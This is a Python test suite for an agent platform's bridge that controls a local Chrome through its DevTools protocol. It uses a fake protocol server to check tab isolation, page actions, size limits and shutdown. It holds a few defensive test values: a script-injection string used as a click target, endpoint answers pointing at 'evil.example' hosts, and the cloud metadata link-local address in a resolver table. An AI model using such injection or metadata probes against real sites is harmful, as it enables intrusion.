"""`host.browser.*` of the laptop bridge (ADR-904 section 4, stage S4b; `agent_platform.hostchrome`): the bridge reaches
only a developer protocol the owner opened on this computer's loopback, works in a tab of its own, answers with the page
after each action in the platform browser's tool shape and never reads more than the page's own script reads.

Two doubles and one real browser: a fake protocol endpoint (`FakeChrome`, a WebSocket server on the loopback that
answers the calls the bridge makes and can fail each of them), a fake `json/version` answer, and a real headless
Chromium (the one the runner's login suites use) started with its own profile, whose `DevToolsActivePort` the bridge
finds exactly as it finds the owner's Chrome."""

from __future__ import annotations

import base64
import contextlib
import hashlib
import http.client
import http.server
import inspect
import ipaddress
import itertools
import json
import os
import re
import shutil
import socket
import subprocess
import threading
import time
from collections.abc import Callable, Iterator
from pathlib import Path
from types import SimpleNamespace
from typing import Any, ClassVar, cast
from urllib.parse import urlsplit

import httpx
import pytest
from playwright.sync_api import sync_playwright  # the Chromium of the runner's login suites (the `test` extra)
from websockets.sync.client import connect
from websockets.sync.server import Server, ServerConnection, serve

from agent_platform import eventio, hostbridge, hostchrome, hostgate
from agent_platform.hostchrome import Unavailable
from agent_platform.state import Home
from agent_platform.wsclient import open_blocking
from tests.platform.tool.test_hostbridge import TASK, FakeAccount, fresh, view

Json = dict[str, Any]
BROWSER_PATH = "/devtools/browser/0b7c6f3e-test"
NO_PROXY: dict[str, Any] = {"proxy": None} if "proxy" in inspect.signature(connect).parameters else {}
"""The tests' own protocol connections (as the owner) never go through a proxy of the environment (websockets 15 and
later read one); the bridge's own client uses none (`agent_platform.wsclient.open_blocking`)."""


@pytest.fixture
def home(tmp_path: Path) -> Home:
    found = Home(tmp_path / "home", "/nonexistent/security", keychain=False)
    found.ensure_dir()
    return found


@pytest.fixture
def user_home(tmp_path: Path) -> Path:
    found = tmp_path / "user"
    found.mkdir()
    return found


class Watch:
    """The off watch as `operate` uses it: off after `after` looks (never by default)."""

    def __init__(self, after: int | None = None) -> None:
        self.after = after
        self.looks = 0

    def off(self, *, now: bool = False) -> bool:
        self.looks += 1
        return self.after is not None and self.looks > self.after


class FakeChrome:
    """A developer-protocol endpoint on the loopback: answers `Target`, `Page`, `Runtime`, `Input` and `Fetch` calls as
    Chrome does, records every call, and fails a method with `errors[method]` (an error answer), `hang` (no answer) or
    `close` (the connection ends)."""

    def __init__(self) -> None:
        self.calls: list[Json] = []
        self.targets: list[Json] = [{"targetId": "OWNER", "type": "page", "url": "https://mail.example/"}]
        self.page = ["https://example.com/", "Example"]
        self.loaded = ["Page.frameStartedLoading", "[]", hostchrome.INTERACTIVE, hostchrome.LOADED]
        """The events after a navigation (`[]` stands for a message that is no object)."""
        self.located: Any = {"x": 10, "y": 20.5, "print": "P1", "covered": False}
        self.evaluated: Json = {"result": {"type": "number", "value": 3}}
        self.snapshot: Any = {
            "text": '- link "More" [ref=e1]',
            "truncated": False,
            "prints": {"e1": "P1"},
            "page": "PAGE1",
        }
        self.guarded: Any = None
        """What the page reads right before a press (`GUARD_JS`); None: the located point, free (`guard`)."""
        self.blocked: Any = {"blocked": False, "reached": True}
        """What the guard of a click noted (`RELEASE_JS`): whether it stopped an event, whether a press reached the
        element; None: the document changed meanwhile."""
        self.keys: Any = {"down": True, "seen": True, "prevented": False, "submitted": True, "implicit": True}
        """What the watch of a typed Enter noted (`RELEASE_KEYS_JS`); None: the document changed meanwhile."""
        self.world: Any = {"executionContextId": 7}
        """The answer of `Page.createIsolatedWorld` (the bridge's own world)."""
        self.navigated: Json = {"frameId": "F"}
        self.blanked: Json = {"frameId": "F"}
        """The answer to the bridge's navigation to `BLANK` at the end of an operation."""
        self.blank_loads = True
        """Whether `BLANK` loads (its `Page.loadEventFired` follows the answer)."""
        self.history: Any = {}
        """The answer of `Page.getNavigationHistory` (the address the bridge keeps)."""
        self.images: list[str] = ["iVBORw0KGgo="]
        self.errors: dict[str, Json] = {}
        self.once: dict[str, Json] = {}
        """Errors the browser answers to the next call of a method only."""
        self.hang: set[str] = set()
        self.close: set[str] = set()
        self.network: list[Json] = []
        """`Network` events the browser sends after a navigation's answer."""
        self.after: dict[str, Any] = {}
        """Events the browser sends after the answer of a method (in the caller's session unless they name one): a list,
        or a function that answers the list each time."""
        self.body: Any = b"<html><body>page</body></html>"
        """The body of a document the bridge reads (`Fetch.takeResponseBodyAsStream`, `IO.read` in the parts it asks
        for, base64 unless `encoded` is False); None: no stream; another value is the answer of every `IO.read`."""
        self.encoded = True
        self.streams: dict[str, int] = {}
        """The streams handed out and how far each was read."""
        self.frames: dict[str, Any] = {}
        """Answers of `Page.getFrameTree` by target (otherwise the target's address)."""
        self.paused: list[str] = []
        """Addresses of requests the browser pauses (`Fetch.requestPaused`) before it answers a navigation; `PAUSED` in
        `loaded` pauses one more while the bridge waits for the page."""
        self.server: Server = serve(self.handler, "127.0.0.1", 0, process_request=self.version)
        self.port = self.server.socket.getsockname()[1]
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def version(self, connection: ServerConnection, request: Any) -> Any:
        """`/json/version` on the same port, as Chrome answers it (for `PORT_ENV`)."""
        if request.path == "/json/version":
            return connection.respond(200, json.dumps({"webSocketDebuggerUrl": self.url}))
        return None

    @property
    def url(self) -> str:
        return f"ws://127.0.0.1:{self.port}{BROWSER_PATH}"

    def methods(self) -> list[str]:
        return [call["method"] for call in self.calls]

    def handler(self, connection: ServerConnection) -> None:
        for message in connection:
            call = json.loads(message)
            self.calls.append(call)
            method = call["method"]
            if method in self.close:
                connection.close()
                return
            if method in self.hang:
                continue
            # an event and a message that is no object come before the answer, as Chrome sends events at any time
            connection.send(json.dumps({"method": "Page.frameNavigated", "params": {}}))
            connection.send("[]")
            connection.send(json.dumps({"id": -1, "result": {}}))  # the answer to a call the bridge never made
            if method in self.errors or method in self.once:
                error = self.errors.get(method) or self.once.pop(method)
                connection.send(json.dumps({"id": call["id"], "error": error}))
                continue
            if method == "Page.navigate" and call.get("params", {}).get("url") == hostchrome.BLANK:
                # the bridge's empty page at the end of an operation: no request, no event of a site
                connection.send(json.dumps({"id": call["id"], "result": self.blanked}))
                if self.blank_loads:
                    loaded = {"method": hostchrome.LOADED, "params": {}, "sessionId": call.get("sessionId")}
                    connection.send(json.dumps(loaded))
                continue
            if method == "Page.navigate":
                for number, url in enumerate(self.paused):
                    connection.send(json.dumps(self.pause(f"R{number}", url, call["sessionId"])))
            answer = self.result(method, call.get("params", {}), call.get("sessionId"))
            connection.send(json.dumps({"id": call["id"], "result": answer}))
            later = self.after.get(method, [])
            for sent in later() if callable(later) else later:
                connection.send(json.dumps({"sessionId": call.get("sessionId"), **sent}))
            if method == "Page.navigate" and not self.navigated_events(connection, call["sessionId"]):
                return

    def navigated_events(self, connection: ServerConnection, session: str) -> bool:
        """The events after a navigation's answer (`network`, then `loaded`); False when `CLOSE` ended the
        connection."""
        for sent in self.network:
            connection.send(json.dumps({**sent, "sessionId": session}))
        for number in range(len(self.paused)):  # the paused documents' loads end
            ended = {"method": "Network.loadingFinished", "params": {"requestId": f"R{number}"}, "sessionId": session}
            connection.send(json.dumps(ended))
        for event in self.loaded:
            if event == "CLOSE":
                connection.close()
                return False
            message: Json = {"method": event, "params": {}, "sessionId": session}
            if event == "PAUSED":  # odd parts of a paused request are answered all the same
                message = {"method": "Fetch.requestPaused", "params": {"requestId": "RL", "request": "odd"}}
            if event == "PAUSED-ODD":
                message = {"method": "Fetch.requestPaused", "params": "odd", "sessionId": session}
            connection.send(event if event == "[]" else json.dumps(message))
        return True

    @staticmethod
    def pause(request: str, url: str, session: str) -> Json:
        params = {"requestId": request, "networkId": request, "request": {"url": url}, "resourceType": "Document"}
        return {"method": "Fetch.requestPaused", "params": params, "sessionId": session}

    def frame(self, session: str | None) -> Json:
        """The main frame of the attached target, at the address the target list names (`frames` overrides it)."""
        target = str(session or "")[2:]
        if target in self.frames:
            return cast(Json, self.frames[target])
        url = next((info["url"] for info in self.targets if info["targetId"] == target), "about:blank")
        return {"frameTree": {"frame": {"id": "F", "url": url}}}

    def result(self, method: str, params: Json, session: str | None = None) -> Any:
        answers: dict[str, Callable[[], Any]] = {
            "Page.getFrameTree": lambda: self.frame(session),
            "Target.getTargets": lambda: {"targetInfos": [*self.targets, "not an object"]},
            "Target.createTarget": lambda: self.create(params["url"]),
            "Target.attachToTarget": lambda: {"sessionId": "S-" + params["targetId"]},
            "Page.navigate": lambda: self.navigated,
            "Page.captureScreenshot": lambda: {"data": self.images.pop(0) if self.images else None},
            "Runtime.evaluate": lambda: self.evaluate(params["expression"]),
            "Input.insertText": lambda: [],  # an answer that is no object counts as empty
            "Fetch.takeResponseBodyAsStream": self.take,
            "Page.getNavigationHistory": lambda: self.history,
            "Page.createIsolatedWorld": lambda: self.world,
            "IO.read": lambda: self.read(str(params["handle"]), int(params["size"])),
        }
        return answers.get(method, dict)()

    def guard(self) -> Any:
        """What the page reads right before a press: by default the located point, free, on the snapshot's page."""
        if self.guarded is not None or not isinstance(self.located, dict):
            return self.guarded
        page = self.snapshot.get("page") if isinstance(self.snapshot, dict) else None
        return {"x": self.located.get("x"), "y": self.located.get("y"), "covered": False, "page": page}

    def take(self) -> Json:
        if self.body is None:
            return {}
        stream = f"ST{len(self.streams) + 1}"
        self.streams[stream] = 0
        return {"stream": stream}

    def read(self, stream: str, size: int) -> Any:
        if not isinstance(self.body, bytes):
            return self.body
        start = self.streams[stream]
        part = self.body[start : start + size]
        self.streams[stream] = start + len(part)
        data = base64.b64encode(part).decode() if self.encoded else part.decode()
        return {"data": data, "base64Encoded": self.encoded, "eof": start + len(part) >= len(self.body)}

    def create(self, url: str) -> Json:
        made = f"T{len(self.targets)}"
        self.targets.append({"targetId": made, "type": "page", "url": url})
        return {"targetId": made}

    def evaluate(self, expression: str) -> Json:
        starting = "addEventListener" in expression
        answers: list[tuple[bool, Callable[[], Any]]] = [
            (expression == hostchrome.PAGE_JS, lambda: self.page),
            (hostchrome.GUARD in expression and starting, self.guard),  # right before a press
            (hostchrome.GUARD in expression, lambda: self.blocked),  # the guard's end: what it noted
            (hostchrome.KEYS in expression and starting, lambda: True),  # the watch of a typed Enter
            (hostchrome.KEYS in expression, lambda: self.keys),
            (hostchrome.REFS in expression and "walk" in expression, lambda: self.snapshot),
            (hostchrome.REFS in expression, lambda: self.located),
        ]
        found = next((answer for matched, answer in answers if matched), None)
        return self.evaluated if found is None else {"result": {"value": found()}}


@pytest.fixture
def chrome(user_home: Path, monkeypatch: pytest.MonkeyPatch) -> Iterator[FakeChrome]:
    """A fake Chrome whose port and path the bridge finds in `DevToolsActivePort`, as the owner's switch writes it."""
    found = FakeChrome()
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    active.write_text(f"{found.port}\n{BROWSER_PATH}\n")
    monkeypatch.setattr(hostchrome, "SETTLE_SECONDS", 0.0)
    monkeypatch.setattr(hostchrome, "QUIET_SECONDS", 0.0)
    monkeypatch.setattr(hostchrome, "STILL_SECONDS", 0.0)
    monkeypatch.setattr(hostchrome, "END_SECONDS", 0.3)
    monkeypatch.setattr(hostchrome, "KEPT", {})
    monkeypatch.setattr(hostchrome, "SEEN", {})
    monkeypatch.setattr(hostchrome, "STEP", 0.0)
    monkeypatch.setattr(hostchrome, "resolve", lambda host: list(NAMES.get(host, [])), raising=False)
    yield found
    found.server.shutdown()


LINK_LOCAL = ".".join(["169", "254"] * 2)
"""The link-local address of a cloud machine's metadata service (assembled at run time: `test_hygiene`)."""
LINK_LOCAL6 = "fe" + "80::1"
PRIVATE = ".".join(["10", "0", "0", "1"])
"""An address of a private network, which is not this computer (assembled at run time: `test_hygiene`)."""
NAMES = {
    "example.com": ["203.0.113.34"],
    "cdn.example": ["2606:2800:220:1::1", "203.0.113.35"],
    "here.example": ["203.0.113.36", "127.0.0.1"],  # one address of this computer is enough
    "probe.test": ["127.0.0.1"],
    "probe6.test": ["::1"],
    "linklocal.test": [LINK_LOCAL],
    "bridge.test": ["127.0.0.1"],
    "other.test": ["127.0.0.1"],  # a second site of the test pages' server
    "rebind.test": ["203.0.113.37"],
    "lan.test": [".".join(["1"] * 4)],  # a public address (assembled at run time: `test_hygiene`)
    "lan6.test": ["2606:4700:4700::1111", ".".join(["1"] * 4)],
    "office.test": [PRIVATE],  # a host of a private network: not public, so its address space is no finding
    "public.test": [".".join(["1"] * 4)],  # the test page behind the proxy of `proxied_chrome`
}
"""What the system resolves names to (the tests' resolver: `hostchrome.resolve`); the browser of the real-browser tests
maps the `.test` names with `--host-resolver-rules`. A name not listed does not resolve."""


def operate(home: Home, user_home: Path, op_type: str, params: Json, watch: Any = None, **options: Any) -> Json:
    return hostchrome.operate(
        home,
        op_type,
        params,
        environ=options.pop("environ", {}),
        user_home=user_home,
        watch=cast(Any, watch or Watch()),
        **options,
    )


def refused(home: Home, user_home: Path, op_type: str, params: Json, **options: Any) -> str:
    with pytest.raises(Unavailable) as found:
        operate(home, user_home, op_type, params, **options)
    return found.value.reason


# --- where the bridge connects ---------------------------------------------------------------------------------------


def _version(status: int, body: Any) -> Any:
    return lambda url, **options: SimpleNamespace(status_code=status, json=lambda: body, url=url, options=options)


def test_the_bridge_connects_only_to_a_loopback_endpoint_the_owner_opened(user_home: Path) -> None:
    """The owner's switch on chrome://inspect writes `DevToolsActivePort` into the profile; a Chrome started with
    `--remote-debugging-port` is named with `PORT_ENV`. Either way only `127.0.0.1` of that port, never a redirect or
    an address the endpoint names."""
    with pytest.raises(Unavailable) as missing:
        hostchrome.endpoint({}, user_home)
    assert missing.value.reason == "no_browser"
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    for broken in ("", "9222\n", "port\n/devtools/browser/x\n", "0\n/devtools/browser/x\n", "9222\n/json/version\n"):
        active.write_text(broken)
        with pytest.raises(Unavailable):
            hostchrome.endpoint({}, user_home)
    active.write_bytes(b"\xff\xfe")
    with pytest.raises(Unavailable):
        hostchrome.endpoint({}, user_home)
    active.write_text(f"9222\n{BROWSER_PATH}\n")
    assert hostchrome.endpoint({}, user_home) == f"ws://127.0.0.1:9222{BROWSER_PATH}"
    asked: list[Any] = []

    def get(url: str, **options: Any) -> Any:
        asked.append((url, options))
        return SimpleNamespace(
            status_code=200, json=lambda: {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333{BROWSER_PATH}"}
        )

    environ = {hostchrome.PORT_ENV: "9333"}
    assert hostchrome.endpoint(environ, user_home, get) == f"ws://127.0.0.1:9333{BROWSER_PATH}"
    options = {"timeout": 3.0, "follow_redirects": False, "trust_env": False}
    assert asked == [("http://127.0.0.1:9333/json/version", options)]
    for port in ("x", "0", "65536", "-1"):
        with pytest.raises(Unavailable):
            hostchrome.endpoint({hostchrome.PORT_ENV: port}, user_home, get)
    for answer in (
        _version(404, {}),
        _version(200, ["not an object"]),
        _version(200, {"webSocketDebuggerUrl": 5}),
        _version(200, {"webSocketDebuggerUrl": f"ws://devtools.example:9333{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:93330{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": f"ws://127.0.0.1:9333.evil.example{BROWSER_PATH}"}),
        _version(200, {"webSocketDebuggerUrl": "ws://127.0.0.1:9333/devtools/page/x"}),
    ):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, answer)

    def unreachable(url: str, **options: Any) -> Any:
        raise httpx.ConnectError("refused")

    def not_json(url: str, **options: Any) -> Any:
        return SimpleNamespace(status_code=200, json=lambda: json.loads("<html>"))

    for get_failing in (unreachable, not_json):
        with pytest.raises(Unavailable):
            hostchrome.endpoint(environ, user_home, get_failing)


def test_no_browser_listening_is_no_browser(home: Home, user_home: Path) -> None:
    active = user_home / hostchrome.ACTIVE_PORT
    active.parent.mkdir(parents=True)
    with contextlib.closing(socket.socket()) as probe:
        probe.bind(("127.0.0.1", 0))
        port = probe.getsockname()[1]
    active.write_text(f"{port}\n{BROWSER_PATH}\n")  # nobody listens there
    assert refused(home, user_home, "host.browser.snapshot", {}) == "no_browser"


# --- the bridge's own tab --------------------------------------------------------------------------------------------


def test_the_bridge_works_in_a_tab_of_its_own_and_keeps_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    first = operate(home, user_home, "host.browser.snapshot", {})
    assert first == {
        "ok": True,
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": '- link "More" [ref=e1]',
        "truncated": False,
    }
    created = [call for call in chrome.calls if call["method"] == "Target.createTarget"]
    assert [call["params"] for call in created] == [hostchrome.NEW_TAB]
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T1"}
    # the owner's tab is never attached or driven
    attached = [call["params"]["targetId"] for call in chrome.calls if call["method"] == "Target.attachToTarget"]
    assert attached == ["T1"]
    assert all(call.get("sessionId") in (None, "S-T1") for call in chrome.calls)
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 1  # kept
    # the kept tab closed by the owner, or a record that does not read: a new one
    chrome.targets = [target for target in chrome.targets if target["targetId"] != "T1"]
    operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 2
    for broken in ("{", '["T9"]', '{"target": 5}'):
        (home.path / hostchrome.TAB_FILE).write_text(broken)
        operate(home, user_home, "host.browser.snapshot", {})
    assert chrome.methods().count("Target.createTarget") == 5
    # the protocol domains the bridge uses: never Storage (cookies), Browser only for its downloads (no passwords)
    used = set(chrome.methods())
    domains = {"Target", "Page", "Runtime", "Input", "Fetch", "Network", "ServiceWorker", "Browser", "Emulation"}
    assert {method.split(".")[0] for method in used} <= domains
    assert {method for method in used if method.startswith("Browser.")} == {"Browser.setDownloadBehavior"}
    # Emulation: only to have the tab count as shown while an operation's session lasts (defect P)
    assert {method for method in used if method.startswith("Emulation.")} == {"Emulation.setFocusEmulationEnabled"}
    # Network: its events and the bypass of the site's service workers; ServiceWorker: its events (and unregister)
    assert {method for method in used if method.startswith("Network.")} == {
        "Network.enable",
        "Network.setBypassServiceWorker",
    }
    assert {method for method in used if method.startswith("ServiceWorker.")} == {"ServiceWorker.enable"}


# --- the actions -----------------------------------------------------------------------------------------------------


def test_navigate_waits_for_the_page_and_answers_it(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.navigate", {"url": "https://example.com/"})
    assert (found["ok"], found["snapshot"]) == (True, '- link "More" [ref=e1]')
    navigate = next(call for call in chrome.calls if call["method"] == "Page.navigate")
    assert (navigate["params"], navigate["sessionId"]) == ({"url": "https://example.com/"}, "S-T1")
    assert chrome.methods().index("Page.enable") < chrome.methods().index("Page.navigate")
    chrome.loaded = [hostchrome.INTERACTIVE]  # the document is ready, its pictures still load
    quick = operate(
        home, user_home, "host.browser.navigate", {"url": "https://example.com/", "wait_until": "domcontentloaded"}
    )
    assert quick["ok"] is True
    chrome.navigated = {"frameId": "F", "errorText": "net::ERR_NAME_NOT_RESOLVED"}
    failed = operate(home, user_home, "host.browser.navigate", {"url": "https://nowhere.invalid/", "snapshot": False})
    assert failed == {
        "ok": False,
        "error": "the page did not open: net::ERR_NAME_NOT_RESOLVED",
        "url": "https://example.com/",
        "title": "Example",
        "snapshot": None,
        "truncated": False,
    }


def test_a_page_that_never_loads_ends_at_the_operations_time_and_off_ends_it_at_once(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.loaded = [hostchrome.INTERACTIVE]  # never loaded
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 0.3)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    monkeypatch.setattr(hostchrome, "OPERATION_SECONDS", 60.0)
    watch = Watch(after=4)
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}, watch=watch) == "off"
    # the browser ends the connection while the bridge waits for the page
    chrome.loaded = ["CLOSE"]
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    # switched off before anything starts: no connection at all
    before = len(chrome.calls)
    assert refused(home, user_home, "host.browser.snapshot", {}, watch=Watch(after=0)) == "off"
    assert len(chrome.calls) == before


def test_click_presses_the_middle_of_the_target(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.click", {"target": "e1", "snapshot": False})
    assert found["ok"] is True
    mouse = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchMouseEvent"]
    assert [(event["type"], event["x"], event["y"], event["button"]) for event in mouse] == [
        ("mouseMoved", 10.0, 20.5, "none"),
        ("mousePressed", 10.0, 20.5, "left"),
        ("mouseReleased", 10.0, 20.5, "left"),
    ]
    locate = next(call for call in chrome.calls if hostchrome.REFS in call["params"].get("expression", ""))
    assert '("e1", false, true, false)' in locate["params"]["expression"]  # the target as JSON, never as code
    for located, error in (
        (None, "no element of that target on the page: take a new snapshot"),
        ({"x": "1", "y": 2}, "no element of that target on the page: take a new snapshot"),
        ({"error": "selector"}, "the target is no ref of the last snapshot and no valid CSS selector"),
        ({"x": 1, "y": 1, "covered": True}, hostchrome.COVERED),  # another element at the click's point
        ({"x": 1, "y": 1}, hostchrome.COVERED),  # not known to be free
    ):
        chrome.located = located
        assert operate(home, user_home, "host.browser.click", {"target": "e9"})["error"] == error
    chrome.located = {"x": 1, "y": 1, "covered": False}
    injected = '"); alert(1); ("'
    operate(home, user_home, "host.browser.click", {"target": injected})
    expressions = [call["params"]["expression"] for call in chrome.calls if call["method"] == "Runtime.evaluate"]
    # the target as JSON in the guard right before the press, before its end, the page's read and the closing of peers
    assert json.dumps(injected) in expressions[-5]
    assert expressions[-1] == hostchrome.CLOSE_PEERS_JS


def _located(chrome: FakeChrome) -> str:
    """The first expression that located a target (it comes before the snapshot)."""
    return str(
        next(
            call["params"]["expression"]
            for call in chrome.calls
            if hostchrome.REFS in call["params"].get("expression", "")
        )
    )


def test_type_inserts_the_text_and_may_submit(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "hello", "submit": True})
    assert [call["params"] for call in chrome.calls if call["method"] == "Input.insertText"] == [{"text": "hello"}]
    keys = [call["params"] for call in chrome.calls if call["method"] == "Input.dispatchKeyEvent"]
    assert [(key["type"], key["key"]) for key in keys] == [("keyDown", "Enter"), ("keyUp", "Enter")]
    assert '("e2", true, true, false)' in _located(chrome)  # focused and cleared
    chrome.calls.clear()
    operate(home, user_home, "host.browser.type", {"target": "e2", "text": "more", "clear": False})
    assert "Input.dispatchKeyEvent" not in chrome.methods()
    assert '("e2", true, false, false)' in _located(chrome)
    chrome.located = None
    chrome.calls.clear()
    missing = operate(home, user_home, "host.browser.type", {"target": "e7", "text": "x"})
    assert (missing["ok"], "Input.insertText" in chrome.methods()) == (False, False)


def test_evaluate_answers_the_value_as_json_text_and_a_throw_as_a_failed_action(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    found = operate(home, user_home, "host.browser.evaluate", {"expression": "1 + 2", "snapshot": False})
    assert (found["value"], found["truncated"]) == ("3", False)
    call = next(call for call in chrome.calls if call["params"].get("expression") == "1 + 2")
    # no user gesture: the expression opens no popup (Review 1 of #1044 at c68142f, defect 2)
    assert call["params"] == {"expression": "1 + 2", "returnByValue": True, "awaitPromise": True}
    chrome.evaluated = {"result": {"type": "string", "value": "x" * (hostchrome.MAX_VALUE + 10)}}
    long = operate(home, user_home, "host.browser.evaluate", {"expression": "big()"})
    assert (len(long["value"]), long["truncated"]) == (hostchrome.MAX_VALUE, True)
    chrome.evaluated = {"result": {"type": "undefined"}}
    assert operate(home, user_home, "host.browser.evaluate", {"expression": "void 0"})["value"] == "null"
    for details, error in (
        ({"text": "Uncaught", "exception": {"description": "Error: boom\n    at <anonymous>:1:7"}}, "Error: boom"),
        ({"text": "Uncaught"}, "Uncaught"),
        ({}, "the expression threw"),
    ):
        chrome.evaluated = {"result": {}, "exceptionDetails": details}
        failed = operate(home, user_home, "host.browser.evaluate", {"expression": "boom()"})
        assert (failed["ok"], failed["error"].split("\n")[0]) == (False, error)


def test_a_picture_is_bounded(home: Home, user_home: Path, chrome: FakeChrome) -> None:
    found = operate(home, user_home, "host.browser.screenshot", {})
    assert (found["image"], found["snapshot"]) == ({"format": "png", "data": "iVBORw0KGgo="}, None)
    shot = next(call for call in chrome.calls if call["method"] == "Page.captureScreenshot")
    assert shot["params"] == {"format": "png", "captureBeyondViewport": False}
    big = "A" * (hostchrome.MAX_IMAGE + 4)
    chrome.images = [big, big, "/9j/4AAQ"]
    found = operate(home, user_home, "host.browser.screenshot", {"full_page": True, "snapshot": True})
    assert found["image"] == {"format": "jpeg", "data": "/9j/4AAQ"}
    assert found["snapshot"] == '- link "More" [ref=e1]'
    tried = [call["params"] for call in chrome.calls if call["method"] == "Page.captureScreenshot"][-3:]
    assert tried == [
        {"format": "png", "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 80, "captureBeyondViewport": True},
        {"format": "jpeg", "quality": 50, "captureBeyondViewport": True},
    ]
    chrome.images = [big] * 4
    too_large = operate(home, user_home, "host.browser.screenshot", {"full_page": True})
    assert (too_large["ok"], "image" in too_large) == (False, False)
    chrome.images = []  # a browser that answers no picture
    assert operate(home, user_home, "host.browser.screenshot", {})["ok"] is False


def test_an_odd_page_answer_is_an_empty_page_and_an_odd_snapshot_is_empty(
    home: Home, user_home: Path, chrome: FakeChrome
) -> None:
    chrome.page = "not a pair"  # type: ignore[assignment]
    chrome.snapshot = "not an object"
    assert operate(home, user_home, "host.browser.snapshot", {}) == {
        "ok": True,
        "url": "",
        "title": "",
        "snapshot": "",
        "truncated": False,
    }
    chrome.page = ["u" * (hostchrome.MAX_URL + 5), "t" * (hostchrome.MAX_TITLE + 5)]
    chrome.snapshot = {"text": "s" * (hostchrome.MAX_SNAPSHOT + 5), "truncated": True}
    found = operate(home, user_home, "host.browser.snapshot", {})
    assert [len(found[name]) for name in ("url", "title", "snapshot")] == [
        hostchrome.MAX_URL,
        hostchrome.MAX_TITLE,
        hostchrome.MAX_SNAPSHOT,
    ]
    assert found["truncated"] is True


# --- failures --------------------------------------------------------------------------------------------------------


def test_a_browser_that_refuses_hangs_or_drops_the_connection_fails_the_operation(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    chrome.errors["Page.navigate"] = {"code": -32000, "message": "Cannot navigate to invalid URL"}
    assert refused(home, user_home, "host.browser.navigate", {"url": "https://example.com/"}) == "failed"
    chrome.errors = {"Runtime.evaluate": {"code": -32000}}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.errors = {}
    # the bridge's own expression threw: nothing of the page is trusted
    chrome.page = None  # type: ignore[assignment]
    original = chrome.evaluate
    chrome.evaluate = lambda expression: {"exceptionDetails": {"text": "x"}}  # type: ignore[method-assign]
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.evaluate = original  # type: ignore[method-assign]
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.2)
    chrome.hang = {"Target.getTargets"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    chrome.hang = set()
    chrome.close = {"Target.attachToTarget"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"


class TimedWatch:
    """The off watch, off from `at` seconds after its start on (the owner's `host off` while a call waits)."""

    def __init__(self, at: float) -> None:
        self.at = time.monotonic() + at

    def off(self, *, now: bool = False) -> bool:
        return time.monotonic() >= self.at


def test_off_ends_a_call_that_waits_at_once_and_closes_the_tab(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The off switch is looked at while a call waits for the browser's answer, not only between calls; the bridge's tab
    is closed after off, so nothing started in it keeps running (Review 1 of #1044 at ff31704, defect 1)."""
    monkeypatch.setattr(hostchrome, "STEP", 0.05)
    chrome.hang = {"Runtime.evaluate"}
    started = time.monotonic()
    reason = refused(home, user_home, "host.browser.evaluate", {"expression": "1"}, watch=TimedWatch(0.3))
    assert (reason, time.monotonic() - started < 2.0) == ("off", True)
    closed = [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"]
    assert closed == [{"targetId": "T1"}]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    # the next operation opens a new tab of its own
    chrome.hang = set()
    operate(home, user_home, "host.browser.snapshot", {})
    assert json.loads((home.path / hostchrome.TAB_FILE).read_text()) == {"target": "T2"}
    # off while the bridge waits between calls for the page's event: ended as well, and that tab closed
    chrome.loaded = [hostchrome.INTERACTIVE]
    navigate = {"url": "https://example.com/"}
    assert refused(home, user_home, "host.browser.navigate", navigate, watch=TimedWatch(0.3)) == "off"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"][-1] == {"targetId": "T2"}


def test_a_call_past_its_time_closes_the_tab_and_a_browser_that_does_not_close_it_ends_as_well(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(hostchrome, "CALL_SECONDS", 0.3)
    chrome.hang = {"Runtime.evaluate"}
    assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
    assert [call["params"] for call in chrome.calls if call["method"] == "Target.closeTarget"] == [{"targetId": "T1"}]
    # the browser hangs on closing as well, or refuses it: the operation still ends within the closing's own time
    monkeypatch.setattr(hostchrome, "CLOSE_SECONDS", 0.3)
    for failure in ("hang", "errors"):
        chrome.hang = {"Runtime.evaluate", "Target.closeTarget"} if failure == "hang" else {"Runtime.evaluate"}
        chrome.errors = {"Target.closeTarget": {"code": -32602, "message": "No target with given id"}}
        started = time.monotonic()
        assert refused(home, user_home, "host.browser.snapshot", {}) == "failed"
        assert time.monotonic() - started < 2.0
